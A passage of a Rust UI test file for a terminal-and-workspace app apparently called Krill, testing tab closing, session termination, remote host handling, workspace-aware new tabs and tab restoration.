    cx.update(|_, cx| krill_app_core::onboarding::offer(env, cx));
    cx.run_until_parked();
    assert!(cx.debug_bounds("empty-welcome").is_some());

    let new_terminal = cx.debug_bounds("empty-new-terminal").unwrap();
    cx.simulate_click(new_terminal.center(), gpui::Modifiers::default());
    cx.run_until_parked();
    assert!(!layout_of(&view, cx).tabs().is_empty());
    cx.simulate_keystrokes("cmd-w");
    cx.run_until_parked();
    assert!(layout_of(&view, cx).tabs().is_empty());
    assert!(cx.debug_bounds("empty-welcome").is_none());
    assert!(cx.debug_bounds("empty-tagline").is_some());
    std::fs::remove_dir_all(&root).ok();
}

/// 하-3: 사이드바·우측 패널 분할선을 더블클릭하면 기본 너비로 돌아간다.
#[gpui::test]
fn column_divider_double_click_resets_width(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("divider-reset"));
    let defaults = Layout::default();
    let size = cx.update(|window, _| window.viewport_size());
    let (w, y) = (f32::from(size.width), f32::from(size.height) * 0.75);
    drag(cx, point(px(242.), px(y)), point(px(400.), px(y)));
    drag(cx, point(px(w - 283.), px(y)), point(px(w - 400.), px(y)));
    let l = layout_of(&view, cx);
    assert!((l.sidebar_width - 400.).abs() < 0.5, "{}", l.sidebar_width);
    assert!(
        (l.panel_width - defaults.panel_width).abs() > 50.,
        "{}",
        l.panel_width
    );

    let double = |cx: &mut VisualTestContext, x: f32| {
        let at = point(px(x), px(y));
        for click_count in 1..=2 {
            cx.simulate_event(gpui::MouseDownEvent {
                button: MouseButton::Left,
                position: at,
                modifiers: Modifiers::default(),
                click_count,
                first_mouse: false,
            });
            cx.simulate_event(gpui::MouseUpEvent {
                button: MouseButton::Left,
                position: at,
                modifiers: Modifiers::default(),
                click_count,
            });
        }
        cx.run_until_parked();
    };
    let panel = layout_of(&view, cx).panel_width;
    double(cx, w - panel - 3.);
    double(cx, 402.);
    let l = layout_of(&view, cx);
    assert!(
        (l.sidebar_width - defaults.sidebar_width).abs() < 0.5,
        "{}",
        l.sidebar_width
    );
    assert!(
        (l.panel_width - defaults.panel_width).abs() < 0.5,
        "{}",
        l.panel_width
    );
}

/// K11: 탭이 없는 빈 작업 공간에서 ⌘W는 창을 닫는다(macOS 관례).
#[gpui::test]
fn cmd_w_in_empty_workspace_closes_window(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("empty-cmd-w"));
    view.update(cx, |s, cx| s.change(false, cx, |l| l.close_tab(0)));
    cx.run_until_parked();
    assert!(layout_of(&view, cx).tabs().is_empty());
    assert_eq!(cx.windows().len(), 1);
    cx.simulate_keystrokes("cmd-w");
    cx.run_until_parked();
    assert!(
        cx.windows().is_empty(),
        "empty workspace ⌘W closes the window"
    );
}

/// OWE-855: 포커스 칸 세션에 워크트리가 있으면 창 제목이 "Krill — <워크트리>"다.
#[gpui::test]
fn main_window_title_shows_worktree(cx: &mut TestAppContext) {
    struct Fixed;
    impl sidebar::Source for Fixed {
        fn fetch(&self) -> std::io::Result<sidebar::Snapshot> {
            Ok(sidebar::Snapshot {
                sessions: vec![sidebar::Session {
                    id: krill_proto::SessionId(31),
                    status: krill_proto::control::AgentStatus::UNKNOWN,
                    worktree: Some("/repo/wt-title".into()),
                    cwd: Some("/repo/wt-title".into()),
                    account: None,
                }],
                trees: [("/repo".into(), vec!["/repo/wt-title".into()])].into(),
            })
        }
    }
    let (view, cx) = open(cx, state_path("owe855-worktree-title"));
    let app = krill_app_core::i18n::catalog::shell::APP_TITLE.get();
    cx.run_until_parked();
    assert_eq!(cx.window_title().as_deref(), Some(app));
    view.update(cx, |s, cx| {
        let pane = s.layout.focused().expect("focused pane");
        s.change(true, cx, |l| {
            l.set_session(pane, krill_proto::SessionId(31));
        });
        s.sidebar.update(cx, |sb, cx| {
            sb.connect_source(std::sync::Arc::new(Fixed), cx);
        });
    });
    cx.run_until_parked();
    let want = format!("{app} — wt-title");
    assert_eq!(cx.window_title().as_deref(), Some(want.as_str()));
}

/// 종료 요청은 UI 테스트에서 인메모리로 기록한다(실제 데몬/외부 IO를 기다리지 않는다).
fn record_session_closes(
    view: &Entity<Shell>,
    cx: &mut VisualTestContext,
) -> Arc<std::sync::Mutex<Vec<krill_proto::control::Request>>> {
    let requests = Arc::new(std::sync::Mutex::new(Vec::new()));
    let recorded = requests.clone();
    view.update(cx, |s, _| {
        s.close_call = Some(Arc::new(move |request| {
            if matches!(request, krill_proto::control::Request::List) {
                return Ok(krill_proto::control::Reply::Sessions(Vec::new()));
            }
            recorded.lock().unwrap().push(request.clone());
            Ok(krill_proto::control::Reply::Closed)
        }));
    });
    requests
}

#[gpui::test]
fn explicit_close_cmd_w_and_tab_close_terminate_daemon_sessions(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("explicit-close-keys"));
    let requests = record_session_closes(&view, cx);
    cx.simulate_keystrokes("cmd-d");
    view.update(cx, |s, _| {
        for (pane, id) in s.layout.visible().into_iter().zip([101, 102]) {
            s.layout.set_session(pane, SessionId(id));
        }
    });
    cx.simulate_keystrokes("cmd-w");
    cx.run_until_parked();
    assert_eq!(
        *requests.lock().unwrap(),
        vec![krill_proto::control::Request::Close {
            session: SessionId(102)
        }]
    );
    assert_eq!(layout_of(&view, cx).sessions(), vec![SessionId(101)]);
    cx.simulate_keystrokes("cmd-shift-w");
    cx.run_until_parked();
    assert_eq!(
        *requests.lock().unwrap(),
        vec![
            krill_proto::control::Request::Close {
                session: SessionId(102)
            },
            krill_proto::control::Request::Close {
                session: SessionId(101)
            },
        ]
    );
}

#[gpui::test]
fn explicit_close_bulk_closes_all_split_sessions_and_keeps_pinned_tabs(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("explicit-close-bulk"));
    let requests = record_session_closes(&view, cx);
    cx.simulate_keystrokes("cmd-t cmd-t cmd-d");
    view.update(cx, |s, cx| {
        for index in 0..s.layout.tabs().len() {
            for pane in s.layout.tab_panes(index) {
                s.layout.set_session(pane, SessionId(u64::from(pane.get())));
            }
        }
        s.layout.toggle_pin_tab(0);
        s.close_other_tabs(1, cx);
    });
    cx.run_until_parked();
    assert_eq!(
        requests.lock().unwrap().len(),
        2,
        "both split panes terminate"
    );
    assert_eq!(
        layout_of(&view, cx).tabs().len(),
        2,
        "pinned and kept tabs survive"
    );
}

#[gpui::test]
fn explicit_close_confirmation_cancel_preserves_daemon_session(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("explicit-close-confirm"));
    let requests = record_session_closes(&view, cx);
    let pane = layout_of(&view, cx).active_tab().focused;
    attach_running(&view, cx, pane, SessionId(103));
    cx.simulate_keystrokes("cmd-w");
    cx.run_until_parked();
    assert!(requests.lock().unwrap().is_empty());
    view.update(cx, Shell::cancel_running_close);
    assert!(layout_of(&view, cx).pane_exists(pane));
    cx.simulate_keystrokes("cmd-w");
    view.update(cx, Shell::confirm_running_close);
    cx.run_until_parked();
    assert_eq!(
        *requests.lock().unwrap(),
        vec![krill_proto::control::Request::Close {
            session: SessionId(103)
        }]
    );
}

#[gpui::test]
fn explicit_close_preserves_shared_session_and_host_identity(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("explicit-close-shared"));
    let requests = record_session_closes(&view, cx);
    cx.simulate_keystrokes("cmd-t cmd-t");
    view.update(cx, |s, _| {
        for index in 0..s.layout.tabs().len() {
            let pane = s.layout.tab_panes(index)[0];
            s.layout.set_session(pane, SessionId(104));
            if index == 0 {
                s.layout
                    .set_host(pane, krill_app_core::hosts::HostId::Remote("other".into()));
            }
        }
    });
    cx.simulate_keystrokes("cmd-w");
    cx.run_until_parked();
    assert!(
        requests.lock().unwrap().is_empty(),
        "another local pane owns the same session"
    );
    cx.simulate_keystrokes("cmd-w");
    cx.run_until_parked();
    assert_eq!(
        requests.lock().unwrap().len(),
        1,
        "remote ID must not prevent closing the local session"
    );
}

#[gpui::test]
fn explicit_close_switching_tabs_and_closing_window_preserve_sessions(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("explicit-close-preserve"));
    let requests = record_session_closes(&view, cx);
    view.update(cx, |s, _| {
        let pane = s.layout.active_tab().focused;
        s.layout.set_session(pane, SessionId(105));
    });
    cx.simulate_keystrokes("cmd-t cmd-shift-[");
    cx.run_until_parked();
    cx.update(|window, _| window.remove_window());
    cx.run_until_parked();
    assert!(requests.lock().unwrap().is_empty());
}

#[gpui::test]
fn explicit_close_sidebar_removes_open_panes_and_sends_close(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("explicit-close-sidebar"));
    let requests = record_session_closes(&view, cx);
    view.update(cx, |s, _| {
        let pane = s.layout.active_tab().focused;
        s.layout.set_session(pane, SessionId(106));
        s.paths = Some(Paths {
            socket: PathBuf::new(),
            holder: PathBuf::new(),
            krilld: PathBuf::new(),
        });
    });
    cx.update(|window, cx| {
        view.update(cx, |s, cx| {
            s.confirm_close_sidebar_session(
                &krill_app_core::hosts::HostId::Local,
                SessionId(106),
                window,
                cx,
            );
        });
    });
    cx.simulate_prompt_answer(krill_app_core::i18n::catalog::resources::KILL_CONFIRM.get());
    cx.run_until_parked();
    assert!(
        layout_of(&view, cx).tabs().is_empty(),
        "no pane remains to respawn the closed session"
    );
    assert_eq!(
        *requests.lock().unwrap(),
        vec![krill_proto::control::Request::Close {
            session: SessionId(106)
        }]
    );
}

#[gpui::test]
fn explicit_close_captures_session_created_before_layout_receives_it(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("explicit-close-pending-create"));
    let requests = record_session_closes(&view, cx);
    view.update(cx, |s, cx| {
        let pane = s.layout.active_tab().focused;
        let live = Live::new(Task::ready(()));
        assert!(close::Creation::publish(&live.creation, SessionId(108)));
        s.live.insert(pane, live);
        s.do_close_pane(pane, cx);
    });
    cx.run_until_parked();
    assert_eq!(
        *requests.lock().unwrap(),
        vec![krill_proto::control::Request::Close {
            session: SessionId(108)
        }]
    );
}

#[gpui::test]
fn explicit_close_marks_inflight_creation_for_termination(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("explicit-close-before-create"));
    let requests = record_session_closes(&view, cx);
    let creation = view.update(cx, |s, cx| {
        let pane = s.layout.active_tab().focused;
        let live = Live::new(Task::ready(()));
        let creation = live.creation.clone();
        s.live.insert(pane, live);
        s.do_close_pane(pane, cx);
        creation
    });
    assert!(
        !close::Creation::publish(&creation, SessionId(109)),
        "late Create result must be terminated by the background worker"
    );
    assert!(
        requests.lock().unwrap().is_empty(),
        "no session ID was available yet"
    );
}

#[gpui::test]
fn explicit_close_reports_daemon_failure(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("explicit-close-failure"));
    view.update(cx, |s, _| {
        let pane = s.layout.active_tab().focused;
        s.layout.set_session(pane, SessionId(110));
        s.close_call = Some(Arc::new(|_| {
            Ok(krill_proto::control::Reply::Failed(
                krill_proto::control::Failure::NoHolder,
            ))
        }));
    });
    cx.simulate_keystrokes("cmd-w");
    cx.run_until_parked();
    assert_eq!(
        view.read_with(cx, |s, _| s.notice.clone()),
        Some(text::SESSION_CLOSE_FAILED.get().to_owned())
    );
}

#[gpui::test]
fn explicit_close_hidden_inflight_creation_is_also_terminated(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("explicit-close-hidden-create"));
    let requests = record_session_closes(&view, cx);
    let creation = view.update(cx, |s, cx| {
        let pane = s.layout.active_tab().focused;
        let creation = Arc::default();
        s.creations.insert(pane, Arc::clone(&creation));
        s.change(true, cx, Layout::new_tab);
        s.do_close_tab(0, cx);
        creation
    });
    cx.run_until_parked();
    assert!(!close::Creation::publish(&creation, SessionId(111)));
    assert!(requests.lock().unwrap().is_empty());
}

#[gpui::test]
fn explicit_close_contended_creation_finishes_off_ui_thread(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("explicit-close-contended-create"));
    let requests = record_session_closes(&view, cx);
    let creation = Arc::new(std::sync::Mutex::new(close::Creation::default()));
    assert!(close::Creation::publish(&creation, SessionId(112)));
    let held = creation.lock().unwrap();
    view.update(cx, |s, cx| {
        let pane = s.layout.active_tab().focused;
        s.creations.insert(pane, Arc::clone(&creation));
        s.do_close_pane(pane, cx);
    });
    drop(held);
    cx.run_until_parked();
    assert!(!close::Creation::publish(&creation, SessionId(113)));
    assert_eq!(
        *requests.lock().unwrap(),
        vec![krill_proto::control::Request::Close {
            session: SessionId(112)
        }]
    );
}

#[gpui::test]
fn shell_accepts_terminal_input_and_clicks_while_working_cards_and_output_advance(
    cx: &mut TestAppContext,
) {
    use krill_proto::control::{AgentState, AgentStatus};
    use krill_proto::screen::{Cell, Msg as _, Op, Revision, Seq, encode_update};
    struct Memory(sidebar::Snapshot);
    impl sidebar::Source for Memory {
        fn fetch(&self) -> std::io::Result<sidebar::Snapshot> {
            Ok(self.0.clone())
        }
    }
    let (view, cx) = open(cx, state_path("shell-working-output"));
    let trees: Vec<PathBuf> = (0..20)
        .map(|i| PathBuf::from(format!("/tmp/krill-busy-repo/tree-{i:02}")))
        .collect();
    let snapshot = sidebar::Snapshot {
        trees: std::collections::BTreeMap::from([("/tmp/krill-busy-repo".into(), trees.clone())]),
        sessions: (0..40)
            .map(|i| sidebar::Session {
                id: SessionId(i + 1),
                status: AgentStatus {
                    state: AgentState::Working,
                    agent: "codex".into(),
                    ..AgentStatus::UNKNOWN
                },
                worktree: Some(trees[usize::try_from(i / 2).unwrap()].clone()),
                cwd: Some(trees[usize::try_from(i / 2).unwrap()].clone()),
                account: None,
            })
            .collect(),
    };
    let (ours, mut peer) = UnixStream::pair().unwrap();
    peer.set_read_timeout(Some(std::time::Duration::from_secs(2)))
        .unwrap();
    let pane = view.update(cx, |s, cx| {
        let pane = s.layout.active_tab().focused;
        s.attach_test(pane, SessionId(1), ours, cx);
        s.layout.set_session(pane, SessionId(1));
        s.sidebar.update(cx, |sidebar, cx| {
            sidebar.connect_source(Arc::new(Memory(snapshot)), cx);
        });
        s.on_window_active_changed(true, cx);
        pane
    });
    cx.run_until_parked();
    let rows = view.read_with(cx, |s, cx| s.sidebar.read(cx).row_count());
    assert!(
        rows > 20 && rows < 100,
        "exercise detailed cards with nested Working sessions"
    );
    let selectors: Vec<&'static str> = (0..rows)
        .map(|i| &*format!("worktree-card-{i}").leak())
        .collect();
    for tick in 1..=24 {
        let mut ops = Vec::new();
        if tick == 1 {
            ops.push(Op::Reset {
                cols: 80,
                lines: 24,
            });
        }
        ops.push(Op::Line {
            line: 0,
            cells: format!("terminal output {tick}")
                .chars()
                .map(|ch| Cell {
                    ch,
                    ..Default::default()
                })
                .collect(),
        });
        let frames = encode_update(Revision(tick), Seq(0), ops).unwrap();
        view.update(cx, |s, cx| {
            for frame in frames {
                let (kind, body) = ipc::read_frame(&mut &frame[..]).unwrap().unwrap();
                assert!(s.on_frame(pane, kind, &body, cx));
            }
        });
        cx.executor()
            .advance_clock(std::time::Duration::from_millis(83));
        cx.run_until_parked();
        cx.simulate_input("x");
        let visible = selectors
            .iter()
            .filter(|selector| cx.debug_bounds(selector).is_some())
            .count();
        assert!(
            visible > 0 && visible < 20,
            "off-screen Working cards stay virtualized: {visible}"
        );
    }
    for _ in 0..24 {
        let (kind, body) = ipc::read_frame(&mut peer).unwrap().unwrap();
        assert_eq!(
            krill_proto::input::Input::decode(kind, &body)
                .unwrap()
                .bytes,
            b"x"
        );
    }
    assert!(!view.read_with(cx, |s, cx| s.history.read(cx).is_open()));
    click(cx, "agent-history-toggle");
    assert!(view.read_with(cx, |s, cx| s.history.read(cx).is_open()));
    click(cx, "agent-history-toggle");
    assert!(!view.read_with(cx, |s, cx| s.history.read(cx).is_open()));
    view.update(cx, |s, cx| {
        s.sidebar.update(cx, |sidebar, cx| {
            sidebar.connect_source(Arc::new(Memory(sidebar::Snapshot::default())), cx);
        });
    });
    cx.run_until_parked();
}

#[gpui::test]
fn disconnected_remote_pane_closes_its_socket_and_retargets_without_losing_held_input(
    cx: &mut TestAppContext,
) {
    use std::io::Read as _;
    use std::sync::atomic::{AtomicBool, AtomicUsize, Ordering};
    let (view, cx) = open(cx, state_path("remote-pane-lifetime"));
    let host = krill_hosts::HostId::Remote("iroh:studio".into());
    let current = Arc::new(AtomicBool::new(true));
    let live = current.clone();
    let target = krill_hosts::HostTarget::remote_with_connector(
        "iroh:studio",
        PathBuf::from("/unused"),
        krill_hosts::RemoteConnector::new(
            || Err(std::io::ErrorKind::NotConnected.into()),
            |_, _| {},
        )
        .with_lifetime(Arc::new(()), move || live.load(Ordering::Acquire)),
    );
    let (ours, mut peer) = UnixStream::pair().unwrap();
    peer.set_read_timeout(Some(std::time::Duration::from_millis(100)))
        .unwrap();
    let pane = view.update(cx, |s, _| {
        let pane = s.layout.active_tab().focused;
        s.layout.set_host(pane, host.clone());
        s.layout.set_session(pane, SessionId(42));
        s.host_targets.insert(host.clone(), target.clone());
        let mut live = Live::new(Task::ready(()));
        live.target = Some(target);
        live.sock = Some(ours.try_clone().unwrap());
        live.pane.link(
            SessionId(42),
            1,
            pane::Writer::spawn(ours).unwrap(),
            krill_proto::input::FEAT_INPUT,
            Now::get(),
        );
        live.pane.pause_account_input();
        live.pane.input(b"held draft", Now::get());
        s.live.insert(pane, live);
        pane
    });
    current.store(false, Ordering::Release);
    view.update(cx, Shell::sync);
    assert_eq!(
        peer.read(&mut [0]).unwrap(),
        0,
        "only the app socket is shut down"
    );
    view.read_with(cx, |s, _| {
        assert!(s.live[&pane].target.is_none());
        assert!(s.live[&pane].sock.is_none());
        assert!(s.live[&pane].pane.keep_account_input());
        assert_eq!(s.layout.session(pane), Some(SessionId(42)));
    });
    let connects = Arc::new(AtomicUsize::new(0));
    let count = connects.clone();
    let replacement = krill_hosts::HostTarget::remote_with_connector(
        "iroh:studio",
        PathBuf::from("/unused"),
        krill_hosts::RemoteConnector::new(
            move || {
                count.fetch_add(1, Ordering::Relaxed);
                Err(std::io::ErrorKind::NotConnected.into())
            },
            |_, _| {},
        )
        .with_lifetime(Arc::new(()), || true),
    );
    view.update(cx, |s, cx| {
        s.host_targets.insert(host, replacement.clone());
        s.sync(cx);
        assert_eq!(s.live[&pane].target.as_ref(), Some(&replacement));
        assert!(s.live[&pane].pane.keep_account_input());
        assert_eq!(s.layout.session(pane), Some(SessionId(42)));
    });
    cx.run_until_parked();
    assert!(
        connects.load(Ordering::Relaxed) > 0,
        "the retained tab uses its replacement connector"
    );
}

#[gpui::test]
fn host_snapshot_does_not_block_menus_or_apply_superseded_sources(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("async-host-snapshot"));
    let host = |id: &str| {
        krill_hosts::ExternalHost::new(
            krill_hosts::RemoteHostSpec {
                id: id.into(),
                label: id.into(),
                address: id.into(),
                port: None,
                identity_file: None,
                remote_socket: None,
            },
            PathBuf::from("/unused"),
            krill_hosts::HostConnectionInfo {
                status: krill_hosts::HostStatus::Connected,
                detail: None,
                error: None,
            },
            || {
                krill_hosts::RemoteConnector::new(
                    || Err(std::io::ErrorKind::NotConnected.into()),
                    |_, _| {},
                )
            },
        )
    };
    let (release, gate) = tokio::sync::oneshot::channel();
    view.update(cx, |shell, cx| {
        shell.next_host_io = Some(gate);
        shell.external_hosts = vec![host("old")];
        shell.sync_hosts(cx);
    });
    cx.run_until_parked();
    view.update(cx, |shell, cx| {
        let generation = shell.host_generation;
        for _ in 0..100 {
            shell.sync_hosts(cx);
        }
        assert_eq!(
            shell.host_generation, generation,
            "refresh ticks coalesce without invalidating an unchanged source"
        );
        assert!(shell.host_refresh_running && shell.host_refresh_again);
        assert_eq!(shell.execution_locations(cx).len(), 1);
        assert!(
            shell
                .target_for_host(&krill_hosts::HostId::Remote("old".into()))
                .is_none()
        );
        shell.external_hosts = vec![host("new")];
        shell.sync_hosts(cx);
    });
    cx.run_until_parked();
    assert!(cx.debug_bounds("panel-column").is_some());
    release.send(()).unwrap();
    cx.run_until_parked();
    view.read_with(cx, |shell, cx| {
        assert!(
            shell
                .target_for_host(&krill_hosts::HostId::Remote("old".into()))
                .is_none()
        );
        assert!(
            shell
                .target_for_host(&krill_hosts::HostId::Remote("new".into()))
                .is_some()
        );
        assert!(
            shell
                .execution_locations(cx)
                .iter()
                .any(|(id, _)| *id == krill_hosts::HostId::Remote("new".into()))
        );
    });
}

/// 손상된 탐색 인덱스(디스크 복원·경쟁으로 entries 범위를 벗어난 경우)에서도
/// 뒤로/앞으로 탐색이 패닉 없이 실패한다.
#[gpui::test]
fn navigation_history_tolerates_corrupt_index_without_panicking(cx: &mut TestAppContext) {
    let path = state_path("nav-history-corrupt-index");
    let (view, cx) = open(cx, path);
    cx.run_until_parked();
    cx.update(|_, cx| {
        view.update(cx, |s, _| {
            s.nav_history.index = 999;
        });
    });
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            assert!(!s.can_navigate_back(cx));
            assert!(!s.can_navigate_forward(cx));
            assert!(!s.navigate_back(None, cx));
            assert!(!s.navigate_forward(None, cx));
        });
    });
}

/// 원격 워크스페이스를 고른 뒤 Cmd+T·새 에이전트는 그 원격 호스트·경로에서 새 세션을 연다
/// (Orca `createNewTerminalTab(activeWorktreeId)` 패리티).
#[gpui::test]
fn cmd_t_and_new_agent_use_selected_remote_workspace(cx: &mut TestAppContext) {
    use krill_app_core::hosts::{HostId, HostStatus, RemoteHostSpec};
    use std::collections::BTreeMap;
    let (view, cx) = open(cx, state_path("cmd-t-remote-ws"));
    let studio_id = HostId::Remote("studio-mac".into());
    let wt = PathBuf::from("/remote/repo/wt-1");
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.host_manager.sync_specs(&[RemoteHostSpec {
                id: "studio-mac".into(),
                label: "Mac Studio".into(),
                address: "owen@studio.local".into(),
                port: None,
                identity_file: None,
                remote_socket: None,
            }]);
            s.sidebar.update(cx, |sb, cx| {
                sb.set_remote_snapshot_for_test(
                    "studio-mac",
                    HostStatus::Connected,
                    sidebar::Snapshot {
                        sessions: Vec::new(),
                        trees: BTreeMap::from([(PathBuf::from("/remote/repo"), vec![wt.clone()])]),
                    },
                    cx,
                );
                // 카드 클릭과 같은 효과: 선택이 바뀌면 실행 위치가 원격으로 따라간다.
                sb.select_worktree(Some(wt.clone()), cx);
            });
        });
    });
    cx.run_until_parked();
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            assert_eq!(
                s.sidebar.read(cx).selected_workspace(),
                Some((studio_id.clone(), wt.clone()))
            );
            assert_eq!(
                s.launch_host, studio_id,
                "workspace selection syncs the execution location"
            );
        });
    });
    // Cmd+T: 같은 원격 호스트의 같은 워크트리에서 새 탭이 열린다.
    cx.simulate_keystrokes("cmd-t");
    cx.update(|_, cx| {
        view.update(cx, |s, _| {
            assert_eq!(s.layout.tabs().len(), 2);
            let pane = s.layout.active_tab().focused;
            assert_eq!(s.layout.host(pane), &studio_id);
            assert_eq!(
                s.launch_for(pane).cwd,
                wt.as_os_str().as_bytes(),
                "cmd-t must open the selected remote worktree, not the remote default dir"
            );
        });
    });
    // 새 에이전트도 같은 원격 워크트리에서 시작한다.
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.new_agent("codex".into(), cx);
        });
    });
    cx.run_until_parked();
    cx.update(|_, cx| {
        view.update(cx, |s, _| {
            assert_eq!(s.layout.tabs().len(), 3);
            let pane = s.layout.active_tab().focused;
            assert_eq!(s.layout.host(pane), &studio_id);
            assert_eq!(s.launch_for(pane).cwd, wt.as_os_str().as_bytes());
            assert!(matches!(
                &s.launch_for(pane).program,
                Program::Agent { id } if id == "codex"
            ));
        });
    });
}

/// 로컬 워크스페이스를 고른 뒤 Cmd+T는 그 경로에서 새 탭을 연다(홈 폴백이 아니다).
#[gpui::test]
fn cmd_t_uses_selected_local_workspace(cx: &mut TestAppContext) {
    struct Memory;
    impl sidebar::Source for Memory {
        fn fetch(&self) -> std::io::Result<sidebar::Snapshot> {
            Ok(sidebar::Snapshot {
                sessions: vec![sidebar::Session {
                    id: krill_proto::SessionId(7),
                    status: krill_proto::control::AgentStatus::UNKNOWN,
                    worktree: Some("/repo/tree".into()),
                    cwd: Some("/repo/tree".into()),
                    account: None,
                }],
                ..sidebar::Snapshot::default()
            })
        }
    }
    let (view, cx) = open(cx, state_path("cmd-t-local-ws"));
    let wt = PathBuf::from("/repo/tree");
    view.update(cx, |this, cx| {
        this.sidebar.update(cx, |s, cx| {
            s.connect_source(std::sync::Arc::new(Memory), cx);
        });
    });
    cx.run_until_parked();
    view.update(cx, |this, cx| {
        this.sidebar.update(cx, |s, cx| {
            s.select_worktree(Some(wt.clone()), cx);
        });
    });
    cx.run_until_parked();
    cx.simulate_keystrokes("cmd-t");
    view.update(cx, |s, cx| {
        assert_eq!(
            s.sidebar.read(cx).selected_workspace(),
            Some((krill_app_core::hosts::HostId::Local, wt.clone()))
        );
        assert_eq!(s.layout.tabs().len(), 3);
        let pane = s.layout.active_tab().focused;
        assert_eq!(s.layout.host(pane), &krill_app_core::hosts::HostId::Local);
        assert_eq!(
            s.launch_for(pane).cwd,
            wt.as_os_str().as_bytes(),
            "cmd-t must open the selected local worktree, not home"
        );
    });
}

/// 닫은 칸은 스택에 넣지 않고, 탭의 제목·색·프로그램·위치는 같은 워크스페이스에서 복원한다.
#[gpui::test]
fn reopen_closed_tab_restores_metadata_and_workspace_stack(cx: &mut TestAppContext) {
    use krill_app_core::layout::TabColor;
    let (view, cx) = open(cx, state_path("reopen-metadata"));
    cx.simulate_keystrokes("cmd-shift-t");
    assert_eq!(
        layout_of(&view, cx).tabs().len(),
        1,
        "empty stack is a no-op"
    );
    cx.simulate_keystrokes("cmd-t cmd-t ctrl-2");
    view.update(cx, |s, cx| {
        s.change(true, cx, |l| {
            l.set_tab_title(1, Some("review"));
            l.set_tab_color(1, Some(TabColor::Purple));
        });
        s.do_close_tab(1, cx);
        s.reopen_closed_tab(cx);
    });
    let restored = layout_of(&view, cx);
    assert_eq!(restored.active(), 1);
    assert_eq!(restored.tab_title(1), Some("review"));
    assert_eq!(restored.tab_color(1), Some(TabColor::Purple));
    view.update(cx, |s, cx| {
        s.do_close_tab(1, cx);
        s.new_folder_tab_on(
            krill_app_core::hosts::HostId::Local,
            std::path::Path::new("/another-workspace"),
            Program::Login,
            cx,
        );
        let count = s.layout.tabs().len();
        s.reopen_closed_tab(cx);
        assert_eq!(
            s.layout.tabs().len(),
            count,
            "another workspace must not consume the stack"
        );
        s.change(true, cx, |l| l.activate(0));
        s.reopen_closed_tab(cx);
        assert_eq!(s.layout.tab_title(s.layout.active()), Some("review"));
        let before = s.closed_tabs.len();
        s.change(true, cx, |l| l.split(Axis::Horizontal));
        s.do_close_pane(s.layout.focused().unwrap(), cx);
        assert_eq!(
            s.closed_tabs.len(),
            before,
            "closing one split is not a closed tab"
        );
    });
}

#[gpui::test]
fn pinned_tab_has_no_pointer_close_and_menu_close_is_disabled(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("pin-pointer"));
    view.update(cx, |s, cx| {
        s.change(true, cx, |l| {
            l.toggle_pin_tab(0);
        });
    });
    cx.run_until_parked();
    assert!(cx.debug_bounds("close-tab-0").is_none());
    let tab = cx.debug_bounds("session-tab-0").unwrap().center();
    cx.simulate_mouse_down(tab, MouseButton::Middle, Modifiers::default());
    cx.simulate_mouse_up(tab, MouseButton::Middle, Modifiers::default());
    cx.run_until_parked();
    assert_eq!(layout_of(&view, cx).tabs().len(), 1);
    assert!(cx.debug_bounds("pinned-tab-close-dialog").is_none());
    cx.simulate_mouse_down(tab, MouseButton::Right, Modifiers::default());
    cx.run_until_parked();
    let close = cx.debug_bounds("tab-menu-close").unwrap().center();
    cx.simulate_click(close, Modifiers::default());
    cx.run_until_parked();
    assert_eq!(layout_of(&view, cx).tabs().len(), 1);
    assert!(cx.debug_bounds("pinned-tab-close-dialog").is_none());
}

#[gpui::test]
fn tab_kind_shortcuts_skip_other_kind(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("tab-kind-shortcuts"));
    cx.simulate_keystrokes("cmd-t");
    view.update(cx, |s, cx| {
        s.open_file(PathBuf::from("/tmp/krill-kind.txt"), cx);
    });
    cx.run_until_parked();
    assert!(layout_of(&view, cx).is_editor_tab(2));
    cx.simulate_keystrokes("ctrl-1 cmd-alt-]");
    assert_eq!(layout_of(&view, cx).active(), 1);
    cx.simulate_keystrokes("cmd-alt-]");
    assert_eq!(layout_of(&view, cx).active(), 0);
    cx.simulate_keystrokes("ctrl-3 cmd-alt-]");
    assert_eq!(
        layout_of(&view, cx).active(),
        2,
        "only editor stays selected"
    );
    cx.simulate_keystrokes("ctrl-pagedown");
    assert_eq!(layout_of(&view, cx).active(), 0);
    cx.simulate_keystrokes("ctrl-pageup");
    assert_eq!(layout_of(&view, cx).active(), 1);
}

#[gpui::test]
fn inactive_window_cancels_mru_preview(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("mru-inactive"));
    cx.simulate_keystrokes("cmd-t cmd-t ctrl-1 ctrl-tab");
    view.update(cx, |s, cx| {
        assert!(s.layout.mru_switching());
        let active = s.layout.active();
        let order = s.layout.mru_order();
        s.on_window_active_changed(false, cx);
        assert!(!s.layout.mru_switching());
        s.commit_mru_switcher(cx);
        assert_eq!(s.layout.active(), active);
        assert_eq!(s.layout.mru_order(), order);
    });
}

#[gpui::test]
fn inline_rename_follows_tab_after_reordering(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("inline-rename-reorder"));
    cx.simulate_keystrokes("cmd-t cmd-t");
    cx.update(|window, cx| {
        view.update(cx, |s, cx| {
            s.begin_tab_rename(1, window, cx);
            s.tab_rename
                .as_ref()
                .unwrap()
                .input
                .update(cx, |input, cx| input.set_value("moved", window, cx));
            s.change(true, cx, |l| l.reorder_tab(1, 2));
            s.finish_tab_rename(true, cx);
